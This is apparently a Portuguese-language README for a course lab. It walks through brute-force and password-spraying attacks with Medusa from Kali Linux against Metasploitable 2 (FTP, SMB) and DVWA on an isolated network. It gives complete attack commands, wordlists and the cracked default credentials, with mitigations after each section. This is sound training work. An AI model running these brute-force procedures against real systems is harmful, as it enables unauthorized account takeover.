# 🛡️ Ataques de Força Bruta com Medusa — Kali Linux

Projeto prático desenvolvido como desafio da trilha de Cybersecurity da [DIO](https://www.dio.me/), com o objetivo de simular, documentar e compreender ataques de força bruta em diferentes serviços (**FTP**, **formulário web** e **SMB**), utilizando o **Kali Linux** e a ferramenta **Medusa** contra ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**).

> ⚠️ **Aviso legal:** todos os testes foram realizados em um ambiente **100% controlado e isolado** (rede host-only no VirtualBox), utilizando máquinas virtuais criadas especificamente para fins educacionais de segurança ofensiva (pentest). Nenhum sistema real, de terceiros ou fora do laboratório foi acessado. Técnicas de força bruta nunca devem ser aplicadas contra sistemas sem autorização explícita.

---

## 🎯 Objetivos do Projeto

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Construir um portfólio técnico compartilhável via GitHub.

---

## 🧰 Ambiente e Ferramentas

| Componente | Função |
|---|---|
| **Kali Linux** | Máquina atacante, com Nmap, Medusa e Enum4linux |
| **Metasploitable 2** | Máquina alvo vulnerável (FTP, SMB) |
| **DVWA** (Damn Vulnerable Web Application) | Aplicação web vulnerável (formulário de login) |
| **VirtualBox** | Virtualização das máquinas, em rede **Host-Only** |
| **Medusa** | Ferramenta de força bruta/password spraying |
| **Nmap** | Enumeração de portas e serviços |
| **Enum4linux** | Enumeração de usuários via SMB |

### Configuração de Rede

As VMs foram conectadas em modo **Host-Only**, garantindo comunicação isolada entre Kali e Metasploitable, sem exposição à internet ou à rede local do host. A conectividade foi validada com `ping` entre as máquinas antes de iniciar os testes.

```bash
ping -c 4 192.168.56.101
```

![Configuração de rede Host-Only - Kali](./images/rede_only_kali.png)
![Configuração de rede Host-Only - Metasploitable](./images/rede_only_metaspoitable.png)
![Teste de conectividade entre as VMs](./images/ping_verificar_comunicacao.png)

---

## 1️⃣ Ataque de Força Bruta via FTP

### Enumeração de Serviços

Escaneamento de portas e versões dos serviços da máquina alvo:

```bash
nmap -sV 192.168.56.101
```

Destaque para a porta **21/tcp (FTP)**, rodando **vsFTPd 2.3.4**.

![Resultado do Nmap mostrando portas abertas](./images/nmap_kali.png)

### Criação das Wordlists

```bash
echo -e "user\nroot\nmsfadmin\nadmin" > users.txt
echo -e "user\\123456\nmsfadmin\nadmin" > pass.txt
```

![Criação das wordlists de usuários e senhas](./images/criando_a_lista_do_brutal.png)

### Execução do Ataque (Medusa)

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` | Arquivo com lista de usuários |
| `-P` | Arquivo com lista de senhas |
| `-M` | Módulo do serviço a ser atacado (FTP) |
| `-t` | Número de threads (tentativas simultâneas) |

**Resultado:**

```
User: msfadmin   Password: msfadmin   [SUCCESS]
```

![Execução do Medusa com credencial encontrada](./images/medusa_brutal.png)

### Validação do Acesso

```bash
ftp 192.168.56.101
```

```
Name: msfadmin
Password: ********
230 Login successful.
```

![Login bem-sucedido no FTP](./images/login_ftp.png)

### Mitigação

- Atualizar/descontinuar o vsFTPd 2.3.4 (versão desatualizada e vulnerável);
- Implementar bloqueio de conta após N tentativas falhas (rate limiting / fail2ban);
- Políticas de senha forte, evitando credenciais padrão/fracas como `msfadmin:msfadmin`;
- Restringir acesso FTP por IP/rede, ou substituir por SFTP;
- Monitorar logs de autenticação para identificar tentativas de força bruta.

---

## 2️⃣ Ataque de Força Bruta via Formulário Web (DVWA)

### Preparação do Ambiente

```bash
dvwa-start
```

A interface foi acessada em `http://127.0.0.1:42001`, com nível de segurança **low**, no módulo **Brute Force**.

![Inicialização do DVWA](./images/iniciar_dvwa.png)
![Formulário de login vulnerável - Brute Force](./images/dvwa_formulario.png)

### Captura de Sessão (Cookies)

Captura do `PHPSESSID` e do nível de segurança via DevTools do navegador:

```
PHPSESSID = db234d4df2d7bfe43ce64fb918bd7605
security  = low
```

![Captura dos cookies de sessão via DevTools](./images/cookies.png)

### Execução do Ataque (Medusa – módulo web-form)

```bash
medusa -h 127.0.0.1 -n 42001 -U users.txt -P pass.txt -M web-form \
  -m FORM:"vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"incorrect" \
  -m CUSTOM-HEADER:"Cookie:PHPSESSID=db234d4df2d7bfe43ce64fb918bd7605; security=low" \
  -t 6
```

| Parâmetro | Significado |
|---|---|
| `-n` | Porta utilizada pela aplicação web (42001) |
| `-m FORM` | Caminho (endpoint) do formulário vulnerável |
| `-m FORM-DATA` | Estrutura dos campos do formulário (método GET) |
| `-m DENY-SIGNAL` | Texto que indica falha de autenticação |
| `-m CUSTOM-HEADER` | Cabeçalho HTTP customizado com o cookie de sessão válido |

**Resultado:**

```
ACCOUNT FOUND: [web-form] Host: 127.0.0.1 User: admin Password: password [SUCCESS]
```

![Credencial encontrada pelo Medusa](./images/accont_found.png)
![Script completo do ataque rodando](./images/medusa_script.png)

### Mitigação

- Implementar CAPTCHA ou desafios anti-automação em formulários de login;
- Rate limiting / bloqueio temporário de IP após múltiplas tentativas falhas;
- MFA (autenticação multifator) para reduzir o impacto de credenciais comprometidas;
- Invalidar sessões (`PHPSESSID`) após mudanças de nível de segurança ou inatividade;
- Monitorar logs de aplicação para identificar padrões de força bruta.

---

## 3️⃣ Password Spraying via SMB com Enumeração de Usuários

### Enumeração de Usuários (Enum4linux)

Com a porta SMB aberta no alvo, foi utilizado o Enum4linux para enumerar usuários válidos do sistema:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

![Execução do Enum4linux](./images/enum4linux.png)
![Lista de usuários encontrados via enumeração SMB](./images/usuarios_encontrados.png)

### Criação das Wordlists

A partir dos usuários enumerados, foi criada a lista `smb_users.txt`, junto com uma lista de 4 senhas comuns (`senhas_spray.txt`) para a técnica de **password spraying** (poucas senhas testadas contra muitos usuários, reduzindo o risco de bloqueio de conta).

![Wordlists de usuários e senhas para o spray](./images/wordlist.png)

### Execução do Ataque (Medusa – módulo smbnt)

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 6 -T 50
```

| Parâmetro | Significado |
|---|---|
| `-U` | Lista de usuários obtida via enumeração |
| `-P` | Lista de senhas (spray) |
| `-M smbnt` | Módulo SMB do Medusa |
| `-t` | Threads por host |
| `-T` | Hosts testados em paralelo |

**Resultado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![Credencial encontrada pelo Medusa via SMB](./images/conta_encontrada_medusa.png)

### Validação do Acesso

A credencial encontrada foi validada listando os compartilhamentos SMB disponíveis:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

```
Sharename    Type    Comment
print$       Disk    Printer Drivers
tmp          Disk    oh noes!
opt          Disk
IPC$         IPC     IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$       IPC     IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin     Disk    Home Directories
```

![Acesso validado via smbclient](./images/smb_entrado.png)

### Mitigação

- Desabilitar o compartilhamento de recursos administrativos (`ADMIN$`, `IPC$`) quando não forem necessários;
- Restringir ou desabilitar enumeração anônima de usuários via SMB (RestrictAnonymous);
- Políticas de bloqueio de conta após tentativas falhas, mesmo com poucas senhas testadas (contra password spraying);
- Atualizar o Samba (versão identificada: 3.0.20-Debian, desatualizada e vulnerável);
- Monitorar e alertar sobre autenticações SMB vindas de múltiplos usuários em curto espaço de tempo.

---

## ✅ Conclusão

Este projeto permitiu simular, de ponta a ponta, três cenários distintos de ataque de força bruta — **FTP**, **formulário web (DVWA)** e **SMB (password spraying com enumeração)** — utilizando o Medusa em um ambiente de laboratório controlado. Em todos os casos, o uso de **credenciais padrão/fracas** foi o fator determinante para o sucesso dos ataques, reforçando a importância de:

- Políticas de senha forte e únicas por serviço;
- Mecanismos de bloqueio de conta e rate limiting;
- Autenticação multifator (MFA);
- Atualização constante de serviços e monitoramento de logs de autenticação.

---

## 🧾 Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
└── images/
    ├── rede_only_kali.png
    ├── rede_only_metaspoitable.png
    ├── ping_verificar_comunicacao.png
    ├── nmap_kali.png
    ├── criando_a_lista_do_brutal.png
    ├── medusa_brutal.png
    ├── login_ftp.png
    ├── iniciar_dvwa.png
    ├── dvwa_formulario.png
    ├── cookies.png
    ├── accont_found.png
    ├── medusa_script.png
    ├── enum4linux.png
    ├── usuarios_encontrados.png
    ├── wordlist.png
    ├── conta_encontrada_medusa.png
    └── smb_entrado.png
```

---

## 📚 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)

---

*Projeto desenvolvido como parte do desafio de Cybersecurity da [Digital Innovation One (DIO)](https://www.dio.me/).*
